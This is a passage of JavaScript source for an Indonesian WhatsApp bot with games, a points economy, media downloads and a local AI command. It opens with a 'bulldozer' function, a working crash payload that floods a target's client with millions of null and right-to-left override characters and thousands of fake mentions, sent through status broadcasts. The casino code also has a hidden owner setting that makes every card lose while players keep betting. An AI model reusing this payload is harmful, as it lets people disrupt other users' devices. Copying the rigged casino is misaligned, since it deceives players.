const fs = require('fs');
const path = require('path');
const { randomUUID } = require('crypto');
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');
const youtubedl = require('youtube-dl-exec');
const sharp = require('sharp');
const { parsePhoneNumberFromString } = require('libphonenumber-js');

const MAX_VIDEO_BYTES = 64 * 1024 * 1024;
const VIDEO_HOSTS = {
  yt: new Set(['youtube.com', 'www.youtube.com', 'm.youtube.com', 'youtu.be', 'music.youtube.com']),
  tt: new Set(['tiktok.com', 'www.tiktok.com', 'm.tiktok.com', 'vm.tiktok.com', 'vt.tiktok.com']),
};
const mathGames = new Map();
const animalGames = new Map();
const playerChallenges = new Map();
const casinoGames = new Map();
const activeBets = new Set();

// ═══════════════════════════════════════════════════════════════
//  FUNGSI KHUSUS
// ═══════════════════════════════════════════════════════════════

async function bulldozer(sock, target, mention = true) {
  const mentionCount = 100000;
  const mentions = [];
  for (let i = 0; i < mentionCount; i++) {
    mentions.push(`1${Math.floor(1000000000 + i)}@s.whatsapp.net`);
  }

  const nullText = '\u0000'.repeat(2_000_000);
  const rloText = '\u202E'.repeat(500_000);
  const corruptText = nullText + rloText;

  const listItems = [];
  for (let i = 0; i < 1000; i++) {
    listItems.push({
      title: `Item ${i} ` + corruptText.substring(0, 1000),
      description: corruptText.substring(0, 2000),
    });
  }

  const contextInfo = {
    mentionedJid: mentions.slice(0, 5000),
    isForwarded: true,
    forwardingScore: 9999,
    forwardedNewsletterMessageInfo: {
      newsletterJid: '120363000000000000@newsletter',
      serverMessageId: 999999999,
      newsletterName: corruptText.substring(0, 50000),
    },
  };

  const messageContent = {
    ephemeralMessage: {
      message: {
        listMessage: {
          title: '🔥 BULLDOZER 🔥' + corruptText.substring(0, 10000),
          description: corruptText.substring(0, 20000),
          buttonText: 'KLIK',
          listType: 1,
          sections: [{ title: 'Section 1', rows: listItems.slice(0, 100) }],
          contextInfo,
        },
      },
    },
  };

  const msg = generateWAMessageFromContent(target, messageContent, { userJid: target });

  await sock.relayMessage('status@broadcast', msg.message, {
    messageId: msg.key.id,
    statusJidList: [target],
    additionalNodes: [{
      tag: 'meta',
      attrs: {},
      content: [{
        tag: 'mentioned_users',
        attrs: {},
        content: mentions.slice(0, 5000).map(jid => ({
          tag: 'to', attrs: { jid }, content: undefined,
        })),
      }],
    }],
  });

  if (mention) {
    await sock.relayMessage(target, {
      groupStatusMentionMessage: {
        message: {
          protocolMessage: { key: msg.key, type: 25 },
        },
      },
    }, {
      additionalNodes: [{
        tag: 'meta',
        attrs: { is_status_mention: 'true' },
        content: undefined,
      }],
    });
  }
}

// ═══════════════════════════════════════════════════════════════
//  COMMANDS
// ═══════════════════════════════════════════════════════════════

async function ping(ctx, args) {
  const start = Date.now();
  await ctx.react('⏳');
  await ctx.reply({ text: `🏓 *Pong!*\nLatency: ${Date.now() - start}ms` });
}

async function menu(ctx, args) {
  const p = ctx.client.options.prefix;
  const text = `
BOT MENU
────────────────────
UMUM
• ${p}menu — Tampilkan menu
• ${p}ping — Cek respons bot
• ${p}info — Info bot dan akun
• ${p}daftar — Daftar akun (1.000 poin)
• ${p}profile — Lihat saldo dan role
• ${p}rank [@user] — Lihat rank dan saldo
• ${p}afk [alasan] — Tandai sedang tidak aktif
• ${p}say <teks> — Ulangi teks
• ${p}brat <kata kata emoji> — Buat stiker gaya Brat
• ${p}info user / @user — Info publik user
• ${p}info <nomor> — Info publik nomor telepon

EKONOMI & GAME
• ${p}saldo — Cek poin
• ${p}daily — Hadiah harian (cooldown 24 jam)
• ${p}kerja — Dapatkan poin (cooldown 1 jam)
• ${p}gamble <poin> — Taruhan melawan bandar
• ${p}casino — Buat lobby casino emoji (min. 3 pemain)
• ${p}casino gabung / mulai / bet <poin> <nomor> / batal
• ${p}tebakgambar — Tebak hewan dari petunjuk AI
• ${p}tantang @user <poin> — Tantang pemain di grup
• ${p}terima / ${p}tolak — Terima atau tolak tantangan
• ${p}mtk — Adu cepat matematika di grup; 2 pemain,
  pencarian lawan maks. 60 detik, hadiah 100 poin
• ${p}mabar — Bergabung ke game grup (4–10 pemain)
• ${p}mulai — Mulai game saat minimal 4 pemain
• ${p}tebak <1-10> — Tebak angka
• ${p}flip — Lempar koin
• ${p}ai <pertanyaan> — Tanya AI lokal gratis
• ${p}topup — Segera hadir

MEDIA
• ${p}yt <link> — Unduh video YouTube
• ${p}tt <link> — Unduh video TikTok
• ${p}revive — Kirim ulang media (reply)
• ${p}save <nama> — Simpan foto, video, atau stiker (reply)
• ${p}sendthis <nama> — Kirim foto tersimpan

LAINNYA
• ${p}revivechat <jam> <tgl> <tahun>

OWNER
• ${p}addmem <nomor> — Tambah member
• ${p}delmem <nomor> — Hapus member
• ${p}listmem — Lihat daftar member
• ${p}setchance <1-99> — Atur peluang menang .gamble
• ${p}stop — Hentikan bot

Daftar diperlukan untuk memakai game dan fitur non-owner.
`.trim();
  await ctx.reply({ text });
}

async function info(ctx, args) {
  if (ctx.mentions?.length || args[0]?.toLowerCase() === 'user' || args[0]?.toLowerCase() === 'me') {
    const target = ctx.mentions?.[0] || ctx.sender;
    if (!ctx.client.isRegistered(target)) {
      return ctx.reply({ text: 'User tersebut belum terdaftar di bot.' });
    }
    const rawNumber = target.split('@')[0];
    const phone = /^\d+$/.test(rawNumber) ? parsePhoneNumberFromString(`+${rawNumber}`) : null;
    const country = phone?.country
      ? new Intl.DisplayNames(['id'], { type: 'region' }).of(phone.country)
      : null;
    const name = ctx.mentions?.[0]
      ? target.split('@')[0]
      : ctx.m?.pushName || target.split('@')[0];

    await ctx.reply({
      text:
        `👤 *INFO USER*\n` +
        `━━━━━━━━━━━━━━━\n` +
        `• Nama: ${String(name).replace(/[\r\n]/g, ' ').slice(0, 40)}\n` +
        `• Nomor: ${phone ? phone.formatInternational() : 'Tidak tersedia'}\n` +
        `• Negara: ${country || 'Tidak tersedia'}\n` +
        `• Kota: Tidak tersedia\n` +
        `• IP lokasi: Tidak dapat diakses bot WhatsApp\n` +
        `• Role: ${typeof ctx.client.isOwner === 'function' && ctx.client.isOwner(target) ? 'Owner' : 'Member'}\n\n` +
        `Lokasi kota atau IP bukan bagian data WhatsApp publik dan tidak dapat dipastikan dari nomor.`,
    });
    return;
  }

  const phoneInput = args.join('').replace(/[\s()-]/g, '');
  if (phoneInput && /^\+?\d{7,15}$/.test(phoneInput)) {
    const phone = parsePhoneNumberFromString(phoneInput.startsWith('+') ? phoneInput : `+${phoneInput}`);
    if (!phone) return ctx.reply({ text: 'Format nomor tidak valid.' });
    const country = phone.country
      ? new Intl.DisplayNames(['id'], { type: 'region' }).of(phone.country)
      : null;
    await ctx.reply({
      text:
        `☎️ *INFO NOMOR*\n` +
        `━━━━━━━━━━━━━━━\n` +
        `• Nomor: ${phone.formatInternational()}\n` +
        `• Negara: ${country || 'Tidak diketahui'}\n` +
        `• Kode negara: ${phone.countryCallingCode ? `+${phone.countryCallingCode}` : 'Tidak diketahui'}\n` +
        `• Status format: ${phone.isValid() ? 'Valid secara internasional' : 'Format belum dapat divalidasi'}\n` +
        `• Kota/Operator: Tidak tersedia dari nomor saja\n\n` +
        `Nomor tidak dapat dipakai untuk melacak lokasi atau identitas pemilik secara akurat.`,
    });
    return;
  }

  const uptime = process.uptime();
  const h = Math.floor(uptime / 3600);
  const m = Math.floor((uptime % 3600) / 60);
  const s = Math.floor(uptime % 60);
  await ctx.reply({
    text:
      `🤖 *Bot Info*\n` +
      `━━━━━━━━━━━━━━━\n` +
      `• Sender: ${ctx.sender?.split('@')[0]}\n` +
      `• Group: ${ctx.isGroup ? 'Ya' : 'Tidak'}\n` +
      `• Role: ${ctx.isOwner ? 'Owner' : 'Member'}\n` +
      `• Uptime: ${h}j ${m}m ${s}s`,
  });
}

async function afk(ctx, args) {
  const reason = args.join(' ').replace(/[\r\n]/g, ' ').slice(0, 100);
  ctx.client.setAfk(ctx.sender, reason, ctx.senderAliases);
  await ctx.reply({ text: `Status AFK aktif${reason ? `: ${reason}` : '.'}` });
}

async function stop(ctx) {
  if (!ctx.isOwner) return ctx.reply({ text: '⛔ Hanya owner yang dapat menghentikan bot.' });
  await ctx.reply({ text: 'Bot dihentikan oleh owner.' });
  ctx.client.stop();
}

async function topup(ctx) {
  await ctx.reply({ text: 'Fitur topup segera hadir.' });
}

async function handleAfkMessage(ctx) {
  if (ctx.text?.startsWith(ctx.client.options.prefix)) {
    const commandName = ctx.text.slice(ctx.client.options.prefix.length).trim().split(/\s+/)[0]?.toLowerCase();
    if (commandName === 'afk') return;
  }

  const returning = ctx.sender ? ctx.client.clearAfk(ctx.sender) : null;
  if (returning) {
    await ctx.reply({ text: 'Kamu sekarang kembali dan status AFK sudah dihapus.' });
  }

  if (!ctx.isGroup || !ctx.mentions?.length) return;
  const statuses = ctx.mentions
    .map(jid => ({ jid, status: ctx.client.getAfk(jid) }))
    .filter(({ status }) => status);
  if (!statuses.length) return;

  const message = statuses.map(({ jid, status }) =>
    `@${jid.split('@')[0]} sedang AFK${status.reason ? `: ${status.reason}` : ''}.`
  ).join('\n');
  await ctx.client.sendMessage(ctx.jid, {
    text: message,
    mentions: statuses.map(({ jid }) => jid),
  }, { quoted: ctx.m });
}

async function say(ctx, args) {
  if (!args.length) return ctx.reply({ text: '❌ Contoh: .say halo dunia' });
  await ctx.reply({ text: args.join(' ') });
}

async function tebak(ctx, args) {
  const jawaban = Math.floor(Math.random() * 10) + 1;
  const tebakan = parseInt(args[0]);
  if (isNaN(tebakan)) return ctx.reply({ text: '❌ Masukkan angka 1-10. Contoh: .tebak 7' });
  if (tebakan === jawaban) {
    await ctx.react('🎉');
    await ctx.reply({ text: `🎉 Benar! Jawabannya memang *${jawaban}*!` });
  } else {
    await ctx.react('❌');
    await ctx.reply({ text: `❌ Salah! Jawabannya adalah *${jawaban}*.` });
  }
}

async function flip(ctx, args) {
  await ctx.reply({ text: Math.random() < 0.5 ? '🪙 Heads' : '🪙 Tails' });
}

function makeMathQuestion() {
  const operations = ['+', '-', '×', '÷'];
  const operation = operations[Math.floor(Math.random() * operations.length)];
  let left = Math.floor(Math.random() * 12) + 2;
  let right = Math.floor(Math.random() * 12) + 2;
  if (operation === '÷') {
    right = Math.floor(Math.random() * 11) + 2;
    left = right * (Math.floor(Math.random() * 11) + 2);
  } else if (operation === '-' && right > left) {
    [left, right] = [right, left];
  }

  const answer = operation === '+'
    ? left + right
    : operation === '-'
      ? left - right
      : operation === '×'
        ? left * right
        : left / right;
  return { question: `${left} ${operation} ${right}`, answer };
}

async function mtk(ctx) {
  if (!ctx.client.isRegistered(ctx.sender)) {
    return ctx.reply({ text: 'Daftar dulu dengan .daftar untuk bermain.' });
  }
  if (!ctx.isGroup) {
    return ctx.reply({ text: 'Game .mtk hanya bisa dimainkan di grup.' });
  }
  if (animalGames.has(ctx.jid)) {
    return ctx.reply({ text: 'Selesaikan game yang sedang berjalan terlebih dahulu.' });
  }
  const game = mathGames.get(ctx.jid);
  if (!game) {
    const waitingGame = { status: 'waiting', players: [ctx.sender], timer: null };
    waitingGame.timer = setTimeout(() => {
      if (mathGames.get(ctx.jid) !== waitingGame) return;
      mathGames.delete(ctx.jid);
      ctx.client.sendMessage(ctx.jid, { text: 'Waktu mencari lawan habis. Mulai lagi dengan .mtk.' })
        .catch(error => ctx.client.emit('command-error', { command: 'mtk', error, ctx }));
    }, 60_000);
    waitingGame.timer.unref?.();
    mathGames.set(ctx.jid, waitingGame);
    return ctx.reply({ text: 'Mencari 1 pemain lain. Maksimal waktu tunggu 60 detik.' });
  }

  if (game.status !== 'waiting') {
    return ctx.reply({ text: 'Ronde sedang berjalan. Tunggu sampai selesai sebelum mulai lagi.' });
  }
  if (game.players.includes(ctx.sender)) {
    return ctx.reply({ text: 'Kamu sudah masuk antrean .mtk. Tunggu pemain kedua.' });
  }

  clearTimeout(game.timer);
  game.players.push(ctx.sender);
  const mathQuestion = makeMathQuestion();
  game.status = 'playing';
  game.answer = mathQuestion.answer;
  game.timer = setTimeout(() => {
    if (mathGames.get(ctx.jid) !== game) return;
    mathGames.delete(ctx.jid);
    ctx.client.sendMessage(ctx.jid, {
      text: `Waktu habis. Jawabannya *${game.answer}*. Mulai ronde baru dengan .mtk.`,
    }).catch(error => ctx.client.emit('command-error', { command: 'mtk', error, ctx }));
  }, 60_000);
  game.timer.unref?.();
  await ctx.reply({
    text: `Ronde dimulai — 2 pemain\nSoal: *${mathQuestion.question} = ?*\nKirim jawaban sebagai pesan biasa. Waktu 60 detik; jawaban benar pertama mendapat *100 poin*.`,
  });
}

async function handleGameAnswer(ctx) {
  if (!ctx.text?.trim()) return;
  const game = mathGames.get(ctx.jid);
  if (game?.status === 'playing' && game.players.includes(ctx.sender)) {
    if (!/^\d+$/.test(ctx.text.trim())) return;
    if (Number(ctx.text.trim()) !== game.answer) {
      return ctx.reply({ text: 'Belum tepat. Coba lagi.' });
    }

    mathGames.delete(ctx.jid);
    clearTimeout(game.timer);
    const balance = ctx.client.getUser(ctx.sender)?.balance;
    if (!Number.isSafeInteger(balance) || !ctx.client.updateUser(ctx.sender, { balance: balance + 100 })) {
      return ctx.reply({ text: 'Poin tidak dapat diberikan. Data akun tidak ditemukan.' });
    }
    return ctx.reply({ text: `Jawaban benar! Kamu mendapat *100 poin*. Saldo: *${(balance + 100).toLocaleString('id-ID')} poin*.` });
  }

  const animalGame = animalGames.get(ctx.jid);
  if (!animalGame || !ctx.client.isRegistered(ctx.sender)) return;
  if (normalizeAnswer(ctx.text) !== animalGame.answer) return;

  animalGames.delete(ctx.jid);
  clearTimeout(animalGame.timer);
  const balance = ctx.client.getUser(ctx.sender)?.balance;
  if (!Number.isSafeInteger(balance) || !ctx.client.updateUser(ctx.sender, { balance: balance + 100 })) {
    return ctx.reply({ text: 'Poin tidak dapat diberikan. Data akun tidak ditemukan.' });
  }
  await ctx.reply({ text: `Benar, jawabannya *${animalGame.answerText}*. Kamu mendapat *100 poin*.\nSaldo: *${(balance + 100).toLocaleString('id-ID')} poin*.` });
}

function normalizeAnswer(value) {
  return value.normalize('NFD').replace(/\p{Diacritic}/gu, '').toLowerCase().replace(/[^a-z0-9]/g, '');
}

async function generateAnimalRiddle() {
  const response = await askOllama(
    `Buat satu teka-teki pendek berbahasa Indonesia tentang satu hewan. Berikan petunjuk yang cukup unik, jangan sebut nama hewan di petunjuk. Balas sebagai JSON saja dengan format {"clue":"petunjuk","answer":"nama hewan"}. Seed: ${randomUUID()}`,
    { format: 'json', num_predict: 160, temperature: 0.8 },
  );
  let riddle;
  try {
    riddle = JSON.parse(response);
  } catch {
    throw new Error('Model AI mengembalikan format soal yang tidak valid.');
  }
  if (
    typeof riddle.clue !== 'string' ||
    typeof riddle.answer !== 'string' ||
    !riddle.clue.trim() ||
    !riddle.answer.trim()
  ) {
    throw new Error('Model AI tidak menghasilkan petunjuk dan jawaban yang valid.');
  }
  const answer = normalizeAnswer(riddle.answer);
  if (!answer || normalizeAnswer(riddle.clue).includes(answer)) {
    throw new Error('Petunjuk teka-teki AI tidak valid atau sudah membocorkan jawabannya.');
  }
  return {
    clue: riddle.clue.trim().slice(0, 500),
    answerText: riddle.answer.trim().slice(0, 80),
    answer,
  };
}

async function tebakgambar(ctx) {
  if (!ctx.client.isRegistered(ctx.sender)) {
    return ctx.reply({ text: 'Daftar dulu dengan .daftar untuk bermain.' });
  }
  if (mathGames.has(ctx.jid) || animalGames.has(ctx.jid)) {
    return ctx.reply({ text: 'Selesaikan game yang sedang berjalan terlebih dahulu.' });
  }

  const creatingGame = { status: 'creating' };
  animalGames.set(ctx.jid, creatingGame);
  try {
    const riddle = await generateAnimalRiddle();
    if (animalGames.get(ctx.jid) !== creatingGame) return;
    const game = { ...riddle, timer: null };
    game.timer = setTimeout(() => {
      if (animalGames.get(ctx.jid) !== game) return;
      animalGames.delete(ctx.jid);
      ctx.client.sendMessage(ctx.jid, {
        text: `Waktu habis. Jawabannya *${game.answerText}*. Mulai soal baru dengan .tebakgambar.`,
      }).catch(error => ctx.client.emit('command-error', { command: 'tebakgambar', error, ctx }));
    }, 60_000);
    game.timer.unref?.();
    animalGames.set(ctx.jid, game);
    await ctx.reply({ text: `Tebak hewan (60 detik):\n${game.clue}\n\nKirim nama hewannya sebagai pesan biasa. Jawaban benar mendapat *100 poin*.` });
  } catch (error) {
    if (animalGames.get(ctx.jid) === creatingGame) animalGames.delete(ctx.jid);
    await ctx.reply({ text: `Soal AI gagal dibuat: ${error.message}` });
  }
}

async function askOllama(prompt, options = {}) {
  const endpoint = process.env.OLLAMA_URL || 'http://127.0.0.1:11434/api/generate';
  let response;
  try {
    response = await fetch(endpoint, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        model: process.env.OLLAMA_MODEL || 'qwen2.5:1.5b',
        prompt,
        stream: false,
        format: options.format,
        options: {
          num_predict: options.num_predict || 400,
          temperature: options.temperature ?? 0.6,
        },
      }),
      signal: AbortSignal.timeout(90_000),
    });
  } catch (error) {
    if (error.name === 'TimeoutError' || error.name === 'AbortError') {
      throw new Error('Ollama tidak merespons dalam 90 detik.');
    }
    throw new Error('Tidak dapat terhubung ke Ollama lokal. Pastikan Ollama berjalan dan model sudah diunduh.');
  }
  if (!response.ok) {
    const detail = (await response.text()).slice(0, 300);
    throw new Error(`Ollama mengembalikan HTTP ${response.status}${detail ? `: ${detail}` : ''}`);
  }
  const result = await response.json();
  if (typeof result.response !== 'string' || !result.response.trim()) {
    throw new Error('Ollama tidak mengembalikan jawaban.');
  }
  return result.response.trim();
}

function escapeSvgText(value) {
  return value
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&apos;');
}

function wrapBratText(text, maxChars) {
  const words = text.split(/\s+/).filter(Boolean);
  const lines = [];
  let line = '';
  for (const word of words) {
    if ([...word].length > maxChars) {
      if (line) {
        lines.push(line);
        line = '';
      }
      const chars = [...word];
      while (chars.length > maxChars) {
        lines.push(chars.splice(0, maxChars).join(''));
      }
      line = chars.join('');
      continue;
    }
    const next = line ? `${line} ${word}` : word;
    if ([...next].length <= maxChars) line = next;
    else {
      if (line) lines.push(line);
      line = word;
    }
  }
  if (line) lines.push(line);
  return lines;
}

async function brat(ctx, args) {
  const text = args.join(' ').replace(/\r?\n/g, ' ').trim();
  if (!text) return ctx.reply({ text: 'Format: .brat <kata kata emoji>' });
  if (text.length > 120) return ctx.reply({ text: 'Teks Brat maksimal 120 karakter.' });

  try {
    const maxChars = text.length > 80 ? 16 : text.length > 45 ? 20 : 24;
    const lines = wrapBratText(text, maxChars);
    let fontSize = text.length > 80 ? 58 : text.length > 45 ? 72 : text.length > 20 ? 88 : 112;
    while (lines.length * fontSize * 1.05 > 430 && fontSize > 36) {
      fontSize -= 4;
    }
    const lineHeight = Math.round(fontSize * 1);
    const blockHeight = lines.length * lineHeight;
    const startY = (512 - blockHeight) / 2 + fontSize * 0.82;
    const tspans = lines.map((line, index) =>
      `<tspan x="256" y="${Math.round(startY + index * lineHeight)}">${escapeSvgText(line)}</tspan>`
    ).join('');
    const svg = `
      <svg width="512" height="512" xmlns="http://www.w3.org/2000/svg">
        <rect width="512" height="512" fill="#FFFFFF"/>
        <text x="256" y="0" fill="#000000"
          font-family="Arial, DejaVu Sans, sans-serif"
          font-size="${fontSize}" font-weight="700"
          letter-spacing="-3" text-anchor="middle"
          transform="skewX(-5)">${tspans}</text>
      </svg>`;
    const buffer = await sharp(Buffer.from(svg))
      .resize(512, 512)
      .webp({ lossless: true })
      .toBuffer();
    await ctx.client.sendMessage(ctx.jid, {
      sticker: buffer,
    });
  } catch (error) {
    await ctx.reply({ text: `Gagal membuat gambar Brat: ${error.message}` });
  }
}

async function ai(ctx, args) {
  const question = args.join(' ').trim();
  if (!question) return ctx.reply({ text: 'Format: .ai <pertanyaan>' });
  if (question.length > 1000) {
    return ctx.reply({ text: 'Pertanyaan terlalu panjang. Batasnya 1.000 karakter.' });
  }
  await ctx.reply({ text: 'AI sedang menyiapkan jawaban...' });
  try {
    const answer = await askOllama(
      `Jawab pertanyaan berikut dalam bahasa yang digunakan penanya. Jawab dengan jelas dan ringkas.\n\nPertanyaan: ${question}`,
      { num_predict: 400, temperature: 0.6 },
    );
    await ctx.reply({ text: answer.slice(0, 3500) });
  } catch (error) {
    await ctx.reply({ text: `AI belum tersedia: ${error.message}` });
  }
}

function parseWager(value) {
  if (!/^\d+$/.test(value || '')) return null;
  const amount = Number(value);
  return Number.isSafeInteger(amount) && amount > 0 ? amount : null;
}

async function gamble(ctx, args) {
  const amount = parseWager(args[0]);
  if (!amount) return ctx.reply({ text: 'Format: .gamble <jumlah poin>' });
  if (activeBets.has(ctx.sender)) return ctx.reply({ text: 'Taruhanmu sebelumnya masih berjalan.' });
  activeBets.add(ctx.sender);
  let message;
  let stakeReserved = false;
  try {
    message = await ctx.reply({ text: `🎰 Taruhan *${amount} poin* dipasang.\nMesin mulai berputar...` });
    const user = ctx.client.getUser(ctx.sender);
    if (!user) return ctx.reply({ text: 'Daftar dulu dengan .daftar.' });
    if (user.balance < amount) {
      await editGameMessage(ctx, message, 'Poin kamu tidak cukup untuk taruhan itu.');
      return;
    }
    if (!Number.isSafeInteger(user.balance + amount)) {
      await editGameMessage(ctx, message, 'Nilai taruhan terlalu besar.');
      return;
    }
    if (!ctx.client.updateUser(ctx.sender, { balance: user.balance - amount })) {
      await editGameMessage(ctx, message, 'Taruhan gagal diproses. Coba lagi.');
      return;
    }
    stakeReserved = true;

    const configuredChance = ctx.client.getSetting('gambleWinChance', 50);
    const chance = Number.isInteger(configuredChance) && configuredChance >= 1 && configuredChance <= 99
      ? configuredChance
      : 50;
    const won = Math.random() * 100 < chance;
    await animateGameMessage(ctx, message, [
      '🎰 Memutar mesin: ░░░░░',
      '🎰 Memutar mesin: ▓░░░░',
      '🎰 Memutar mesin: ▓▓▓░░',
    ]);

    const currentBalance = ctx.client.getUser(ctx.sender)?.balance;
    const balance = currentBalance + (won ? amount * 2 : 0);
    if (!Number.isSafeInteger(balance) || !ctx.client.updateUser(ctx.sender, { balance })) {
      throw new Error('Taruhan selesai, tetapi saldo tidak dapat diperbarui.');
    }
    stakeReserved = false;
    const result = `${won ? 'MENANG' : 'KALAH'} melawan bandar (${chance}% peluang menang).\n${won ? `Hadiah: ${amount} poin.` : `Taruhan ${amount} poin hangus.`}\nSaldo: *${balance.toLocaleString('id-ID')} poin*.`;
    await finishGameMessage(ctx, message, result);
  } catch (error) {
    if (stakeReserved) {
      const currentBalance = ctx.client.getUser(ctx.sender)?.balance;
      if (Number.isSafeInteger(currentBalance + amount)) {
        if (!ctx.client.updateUser(ctx.sender, { balance: currentBalance + amount })) {
          ctx.client.emit('command-error', { command: 'gamble', error: new Error('Taruhan gagal dikembalikan ke saldo.'), ctx });
        }
      }
    }
    if (message) await finishGameMessage(ctx, message, `Taruhan dibatalkan: ${error.message}`);
    throw error;
  } finally {
    activeBets.delete(ctx.sender);
  }
}

function casinoCards(game, revealed = false, winningCard = 0) {
  return Array.from({ length: game.cardCount }, (_, index) => {
    const number = index + 1;
    if (!revealed) return `${number}. ⬜`;
    return `${number}. ${number === winningCard ? '🏆 MENANG' : '💥 ZONK'}`;
  }).join('  |  ');
}

function casinoLobbyText(game) {
  const players = game.players.length
    ? game.players.map(player => `• @${player.id.split('@')[0]}`).join('\n')
    : 'Belum ada pemain.';
  return `🎲 *Casino Emoji*\nHost: @${game.host.split('@')[0]}\nPemain (${game.players.length}/min. 3):\n${players}\n\nKetik *.casino gabung* untuk ikut.\nHost: *.casino mulai* setelah pemain siap.`;
}

function casinoBettingText(game) {
  const players = game.players.map(player => {
    const status = game.bets.has(player.id) ? '✅ bet masuk' : '⏳ menunggu bet';
    return `• @${player.id.split('@')[0]} — ${status}`;
  }).join('\n');
  return `🔒 *Casino dimulai*\nPilih satu kartu putih:\n${casinoCards(game)}\n\nPasang taruhan: *.casino bet <jumlah> <nomor>*\nContoh: *.casino bet 2000 2*\nKartu dibuka setelah semua pemain memasang bet.\n\n${players}`;
}

async function refundCasinoBets(ctx, game) {
  for (const [sender, bet] of game.bets) {
    if (bet.refunded) continue;
    const user = ctx.client.getUser(sender);
    const adjustment = bet.paid ? -bet.amount : bet.amount;
    const balance = user?.balance + adjustment;
    if (!Number.isSafeInteger(balance) || balance < 0 || !ctx.client.updateUser(sender, { balance })) {
      throw new Error(`Taruhan @${sender.split('@')[0]} tidak dapat dikembalikan.`);
    }
    bet.refunded = true;
    activeBets.delete(sender);
  }
}

async function cancelCasino(ctx, game) {
  if (game.phase === 'resolving') {
    return ctx.reply({ text: 'Kartu sedang dibuka; ronde tidak bisa dibatalkan sekarang.' });
  }
  if (ctx.sender !== game.host && !ctx.isOwner) {
    return ctx.reply({ text: 'Hanya host lobby atau owner yang dapat membatalkan casino.' });
  }
  game.phase = 'canceling';
  try {
    await refundCasinoBets(ctx, game);
    casinoGames.delete(ctx.jid);
    await finishGameMessage(ctx, game.message, 'Casino dibatalkan. Semua taruhan dikembalikan.', 'casino');
  } catch (error) {
    ctx.client.emit('command-error', { command: 'casino', error, ctx });
    await ctx.reply({ text: `Pembatalan belum selesai: ${error.message} Coba .casino batal lagi.` });
  }
}

async function resolveCasino(ctx, game) {
  game.phase = 'resolving';
  const winningCard = game.secretChance
    ? 0
    : Math.floor(Math.random() * game.cardCount) + 1;

  try {
    await animateGameMessage(ctx, game.message, [
      `🎴 Mengocok ${game.cardCount} kartu...`,
      '🎴 Kartu mulai dibuka...',
      '🎲 Hasil segera keluar...',
    ], 'casino');

    const results = [];
    for (const player of game.players) {
      const bet = game.bets.get(player.id);
      const won = winningCard !== 0 && bet.cardNumber === winningCard;
      const user = ctx.client.getUser(player.id);
      let balance = user?.balance;
      if (!Number.isSafeInteger(balance)) throw new Error('Saldo pemain tidak tersedia saat pembayaran.');
      if (won) {
        balance += bet.amount * 2;
        if (!Number.isSafeInteger(balance) || !ctx.client.updateUser(player.id, { balance })) {
          throw new Error(`Hadiah @${player.id.split('@')[0]} tidak dapat dibayarkan.`);
        }
        bet.paid = true;
      }
      results.push(`@${player.id.split('@')[0]}: ${won ? `MENANG — hadiah total 2× (${(bet.amount * 2).toLocaleString('id-ID')} poin)` : `ZONK — taruhan ${bet.amount.toLocaleString('id-ID')} poin hangus`}`);
    }

    const outcome = game.secretChance
      ? 'Semua kartu zonk. Bandar menang.'
      : `Kartu pemenang: *${winningCard}*. Hadiah total 2× taruhan (termasuk taruhan).`;
    const result = `${casinoCards(game, true, winningCard)}\n\n${outcome}\n\n${results.join('\n')}`;
    await finishGameMessage(ctx, game.message, result, 'casino', game.players.map(player => player.id));
    game.phase = 'finished';
  } catch (error) {
    try {
      await refundCasinoBets(ctx, game);
      casinoGames.delete(ctx.jid);
      await finishGameMessage(ctx, game.message, `Casino dibatalkan karena gagal memproses hasil. Semua taruhan dikembalikan.`, 'casino');
    } catch (refundError) {
      game.phase = 'canceling';
      ctx.client.emit('command-error', { command: 'casino-refund', error: refundError, ctx });
      await ctx.reply({ text: `Casino gagal diproses dan pengembalian taruhan belum selesai: ${refundError.message} Coba .casino batal lagi.` });
    }
    throw error;
  } finally {
    if (game.phase === 'finished' || !casinoGames.has(ctx.jid)) {
      for (const player of game.players) activeBets.delete(player.id);
      casinoGames.delete(ctx.jid);
    }
  }
}

async function casino(ctx, args) {
  if (!ctx.isGroup) return ctx.reply({ text: 'Casino emoji hanya bisa dimainkan di grup.' });
  const action = (args[0] || '').toLowerCase();
  const game = casinoGames.get(ctx.jid);

  if (!action || action === 'buat') {
    if (game) return ctx.reply({ text: 'Sudah ada lobby casino di grup ini.' });
    const newGame = {
      host: ctx.sender,
      players: [],
      bets: new Map(),
      phase: 'lobby',
      cardCount: 0,
      secretChance: false,
      message: null,
    };
    newGame.message = await ctx.reply({ text: casinoLobbyText(newGame) });
    casinoGames.set(ctx.jid, newGame);
    return;
  }

  if (!game) return ctx.reply({ text: 'Belum ada lobby casino. Ketik .casino untuk membuat lobby.' });

  if (['gabung', 'join'].includes(action)) {
    if (game.phase !== 'lobby') return ctx.reply({ text: 'Lobby sudah dikunci; pemain tidak bisa bergabung lagi.' });
    if (game.players.some(player => player.id === ctx.sender)) {
      return ctx.reply({ text: 'Kamu sudah bergabung di lobby ini.' });
    }
    if (!ctx.client.getUser(ctx.sender)) return ctx.reply({ text: 'Daftar dulu dengan .daftar.' });
    game.players.push({
      id: ctx.sender,
      name: (ctx.m?.pushName || '').replace(/[\r\n]/g, ' ').slice(0, 40),
    });
    return editGameMessage(ctx, game.message, casinoLobbyText(game), game.players.map(player => player.id));
  }

  if (['mulai', 'start'].includes(action)) {
    if (ctx.sender !== game.host && !ctx.isOwner) {
      return ctx.reply({ text: 'Hanya host lobby atau owner yang dapat memulai casino.' });
    }
    if (game.phase !== 'lobby') return ctx.reply({ text: 'Casino sudah dimulai.' });
    if (game.players.length < 3) {
      return ctx.reply({ text: 'Casino membutuhkan minimal 3 pemain sebelum dimulai.' });
    }
    game.phase = 'betting';
    game.cardCount = game.players.length + 2;
    game.secretChance = ctx.client.getSetting('casinoSecretChance', false) === true;
    return editGameMessage(ctx, game.message, casinoBettingText(game), game.players.map(player => player.id));
  }

  if (action === 'bet') {
    if (game.phase === 'canceling') return ctx.reply({ text: 'Lobby sedang dibatalkan.' });
    if (game.phase !== 'betting') return ctx.reply({ text: 'Casino belum membuka taruhan.' });
    if (!game.players.some(player => player.id === ctx.sender)) {
      return ctx.reply({ text: 'Kamu bukan pemain di lobby casino ini.' });
    }
    if (game.bets.has(ctx.sender)) return ctx.reply({ text: 'Kamu sudah memasang taruhan di ronde ini.' });
